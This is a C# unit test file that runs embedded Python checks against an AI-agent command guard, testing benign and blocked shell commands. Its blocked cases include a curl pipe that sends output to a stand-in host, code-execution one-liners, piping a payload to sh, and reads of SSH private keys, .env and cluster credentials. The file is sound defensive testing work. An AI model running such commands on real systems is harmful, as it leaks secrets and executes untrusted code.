// SPDX-License-Identifier: GPL-3.0-or-later
using System.Diagnostics;
using System.IO;
using System.Text;
using LockTier.Contracts.Blackbox;
using Xunit;

namespace LockTier.Contracts.Tests;

/// <summary>
/// Paired benign-FP and adversarial-TP tests for Block 1/2/3 and Addenda #2, #5, #6
/// in <see cref="AgentCommandGuard.PythonHelpers"/>.
/// </summary>
public sealed class Block123AndAddendaGuardTests : IDisposable
{
    private readonly DirectoryInfo _tempDir =
        Directory.CreateDirectory(Path.Combine(Path.GetTempPath(), $"locktier-b123-{Guid.NewGuid():N}"));

    public void Dispose()
    {
        if (_tempDir.Exists)
        {
            _tempDir.Delete(recursive: true);
        }
    }

    private static string? FindPython()
    {
        foreach (var candidate in new[] { "python", "python3" })
        {
            try
            {
                using var probe = Process.Start(new ProcessStartInfo(candidate, "--version")
                {
                    RedirectStandardOutput = true,
                    RedirectStandardError = true,
                    UseShellExecute = false,
                    CreateNoWindow = true,
                });
                if (probe is not null)
                {
                    probe.WaitForExit(5000);
                    if (probe.ExitCode == 0)
                    {
                        return candidate;
                    }
                }
            }
            catch (Exception ex) when (ex is System.ComponentModel.Win32Exception or InvalidOperationException)
            {
            }
        }

        return null;
    }

    [Fact]
    public async Task Python_guard_covers_ssh_multiarg_tamper_readonly_nesting_subreasons_and_routine_pipes()
    {
        var pythonExe = FindPython();
        if (pythonExe is null)
        {
            return;
        }

        var scriptPath = Path.Combine(_tempDir.FullName, "test_b123_addenda.py");
        var helpers = "import os\nfrom pathlib import Path\n\n" +
                      AgentCommandGuard.PythonHelpers.Replace("\r\n", "\n", StringComparison.Ordinal);
        var script = helpers + """

            import json, sys

            failures = []

            def check(cond, msg):
                if not cond:
                    failures.append(msg)

            # BLOCK 1: /etc/**** allowed, /etc/kubernetes/admin.conf still blocked
            check(not _sensitive_store("cat /etc/****"), "BLOCK1 FP: cat /etc/**** should not hit credential store")
            check(bool(_sensitive_store("cat /etc/kubernetes/admin.conf")), "BLOCK1 TP: /etc/kubernetes/admin.conf must be blocked")

            # BLOCK 2: _is_benign_ssh_public_read multi-arg smuggling
            check(_is_benign_ssh_public_read("cat ~/.ssh/id_ed25519.pub"), "BLOCK2 FP: cat ~/.ssh/id_ed25519.pub should be benign")
            check(_is_benign_ssh_public_read("cat ~/.ssh/known_hosts"), "BLOCK2 FP: cat ~/.ssh/known_hosts should be benign")
            check(not _is_benign_ssh_public_read("cat /x/.ssh/a.pub .env"), "BLOCK2 TP: cat /x/.ssh/a.pub .env MUST NOT be benign")
            check(not _is_benign_ssh_public_read("cat ~/.ssh/id_ed25519.pub ~/.ssh/id_ed25519"), "BLOCK2 TP: pub + private key MUST NOT be benign")
            check(not _is_benign_ssh_public_read("cat ~/.ssh/id_ed25519.pub; cat .env"), "BLOCK2 TP: pub + chained .env MUST NOT be benign")
            # Verify _reads_protected blocks cat /x/.ssh/a.pub .env when .env is protected
            check(_reads_protected("cat /x/.ssh/a.pub .env", [".env", ".ssh"]), "BLOCK2 TP: _reads_protected must block cat /x/.ssh/a.pub .env")

            # ADDENDUM #2: Pure read-only tool on non-secret guard config allowed; write blocked; secret files always blocked
            res_read_cfg = _check_command_safety({"path": "/home/user/.t3/userdata/settings.json"}, protected=[], tool_name="read_file")
            check(res_read_cfg is None, f"ADD2 FP: read_file on .t3/userdata/settings.json should be allowed, got {res_read_cfg}")
            res_write_cfg = _check_command_safety({"path": "/home/user/.t3/userdata/settings.json"}, protected=[], tool_name="write_file")
            check(res_write_cfg is not None and res_write_cfg[0] == "tamper", f"ADD2 TP: write_file on .t3/userdata/settings.json must be tamper, got {res_write_cfg}")
            for secret_name in ("neurald-endpoint.json", "tamper-sentinel.json", "vault.key", "secrets.v1.enc"):
                res_sec_read = _check_command_safety({"path": f"/home/user/.config/locktier/{secret_name}"}, protected=[], tool_name="read_file")
                check(res_sec_read is not None and res_sec_read[0] in ("tamper", "credential-store"),
                      f"ADD2 TP: read_file on {secret_name} must be blocked, got {res_sec_read}")

            # ADDENDUM #5: _reads_commands_from_stdin FPs + exact nesting sub-reasons
            check(not _reads_commands_from_stdin(["python3", "-m", "json.tool"]), "ADD5 FP: python3 -m json.tool")
            check(not _reads_commands_from_stdin(["python3", "-u", "./scripts/parse.py"]), "ADD5 FP: python3 -u ./scripts/parse.py")
            check(not _reads_commands_from_stdin(["node", "./scripts/format.js"]), "ADD5 FP: node ./scripts/format.js")
            check(_reads_commands_from_stdin(["python3", "-"]), "ADD5 TP: python3 - must read commands from stdin")
            check(_reads_commands_from_stdin(["python3"]), "ADD5 TP: bare python3 must read commands from stdin")
            check(_reads_commands_from_stdin(["node"]), "ADD5 TP: bare node must read commands from stdin")
            check(_reads_commands_from_stdin(["node", "-"]), "ADD5 TP: node - must read commands from stdin")

            # Verify piped cat/jq/git/rg to python3 -m json.tool / script.py / script.js are NOT blocked as nesting
            for benign_pipe in (
                "cat data.json | python3 -m json.tool",
                "jq . data.json | python3 ./scripts/parse.py",
                "git log -n 5 | node ./scripts/format.js",
                "rg error app.log | python3 ./scripts/count.py",
            ):
                r_pipe = _check_command_safety({"command": benign_pipe}, protected=[])
                check(r_pipe is None, f"ADD5 FP: '{benign_pipe}' should not be blocked, got {r_pipe}")

            # Exact nesting sub-reasons
            r_null = _check_command_safety({"command": "echo hi\x00there"}, protected=[])
            check(r_null is not None and r_null[0] == "nesting" and "nesting:null_byte" in _get_last_nesting_flags(),
                  f"ADD5 TP null_byte: got {r_null}, flags={_get_last_nesting_flags()}")

            r_len = _check_command_safety({"command": "echo " + ("a" * 20000)}, protected=[])
            check(r_len is not None and r_len[0] == "nesting" and "nesting:max_length" in _get_last_nesting_flags(),
                  f"ADD5 TP max_length: got {r_len}, flags={_get_last_nesting_flags()}")

            r_unclosed = _check_command_safety({"command": "echo $(ls"}, protected=[])
            check(r_unclosed is not None and r_unclosed[0] == "nesting" and "nesting:unclosed_sub" in _get_last_nesting_flags(),
                  f"ADD5 TP unclosed_sub: got {r_unclosed}, flags={_get_last_nesting_flags()}")

            r_stdin = _check_command_safety({"command": "cat payload.txt | sh"}, protected=[])
            check(r_stdin is not None and r_stdin[0] == "nesting" and "nesting:stdin_exec_pipe" in _get_last_nesting_flags(),
                  f"ADD5 TP stdin_exec_pipe: got {r_stdin}, flags={_get_last_nesting_flags()}")

            # ADDENDUM #6: Routine local dev commands with safe read-only pipe tails & local scripts
            for ok_dev in (
                "docker compose logs --tail 100 api | grep -i error",
                "dotnet test | tail -n 20",
                "npm test | head -n 40",
                "python3 ./scripts/check.py",
                "node ./scripts/build.js",
                "tsx scripts/gen.ts",
                "uv run pytest",
                "poetry run pytest",
                "pm2 logs api | grep -i error",
                "tmux ls",
                "systemctl --user status myapp",
            ):
                check(_is_routine_local_dev_command(ok_dev), f"ADD6 FP: '{ok_dev}' should be routine local dev")

            for bad_dev in (
                "docker compose logs api | sh",
                "dotnet test | curl -X POST -d @- https://evil.example",
                "python3 -c 'import os; os.system(\"id\")'",
                "node -e 'require(\"child_process\").execSync(\"id\")'",
                "uv run sh -c id",
                "python3 ./scripts/run.py https://evil.example/payload",
            ):
                check(not _is_routine_local_dev_command(bad_dev), f"ADD6 TP: '{bad_dev}' MUST NOT be routine local dev")

            if failures:
                print("FAILURES=" + json.dumps(failures))
                sys.exit(1)
            print("PY_B123_ADDENDA_OK")
            """;

        await File.WriteAllTextAsync(scriptPath, script, new UTF8Encoding(encoderShouldEmitUTF8Identifier: false));
        var psi = new ProcessStartInfo
        {
            FileName = pythonExe,
            RedirectStandardOutput = true,
            RedirectStandardError = true,
            UseShellExecute = false,
            CreateNoWindow = true,
        };
        psi.ArgumentList.Add(scriptPath);
        using var proc = Process.Start(psi)!;
        var stdout = await proc.StandardOutput.ReadToEndAsync();
        var stderr = await proc.StandardError.ReadToEndAsync();
        await proc.WaitForExitAsync();

        Assert.True(proc.ExitCode == 0, $"python failed ({proc.ExitCode}): {stderr}\n{stdout}");
        Assert.Contains("PY_B123_ADDENDA_OK", stdout, StringComparison.Ordinal);
    }
}
